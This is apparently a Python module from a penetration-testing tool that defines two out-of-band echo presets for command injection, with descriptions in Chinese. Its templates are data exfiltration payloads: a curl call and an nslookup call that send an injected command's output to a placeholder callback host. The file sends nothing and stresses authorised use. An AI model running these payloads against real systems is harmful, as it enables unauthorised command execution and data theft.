"""Out-of-band callback echo presets (placeholders only; nothing is sent)."""
from ..factories import echo
from ..models import EchoPreset


def get_echoes() -> list[EchoPreset]:
    return [
        echo(
            "echo-http-callback", "HTTP 回调占位", "oob", "curl http://{CALLBACK}/?d=$(cmd)",
            category="回显骨架 · 带外 HTTP",
            description="HTTP 带外回显占位骨架；{CALLBACK} 由用户在授权环境中替换。本工具不解析、不访问、不发送请求。",
            injection_use="目标可出站时的 HTTP 带外回显占位。",
            prerequisites=["目标可出站访问 {CALLBACK}", "目标具备 curl 等 HTTP 客户端（或可用等价命令替换）", "已获授权使用回调地址"],
            version_notes="取决于目标可用客户端与网络策略。",
            risk_note="仅骨架；不发送请求；不提供回调地址。",
            placeholder_names=["CALLBACK"],
            conflicts=["egress-limited", "http-callback-limited"],
            requires_egress=True,
            requires_callback=True,
            priority=1.5,
        ),
        echo(
            "echo-dns-callback", "DNS 回调占位", "oob", "nslookup $(cmd).{CALLBACK}",
            category="回显骨架 · 带外 DNS",
            description="DNS 带外回显占位骨架；{CALLBACK} 由用户替换。本工具不解析域名、不查询 DNS、不发送请求。",
            injection_use="目标允许 DNS 出站时的带外回显占位。",
            prerequisites=["目标可进行 DNS 查询并访问 {CALLBACK}", "具备 nslookup 等工具或可替换为等价命令", "已获授权使用回调域"],
            version_notes="取决于目标工具与 DNS 策略。",
            risk_note="仅骨架；不解析域名、不发送请求；不提供回调地址。",
            placeholder_names=["CALLBACK"],
            conflicts=["egress-limited", "dns-limited"],
            requires_egress=True,
            requires_dns=True,
            priority=1.2,
        ),
    ]
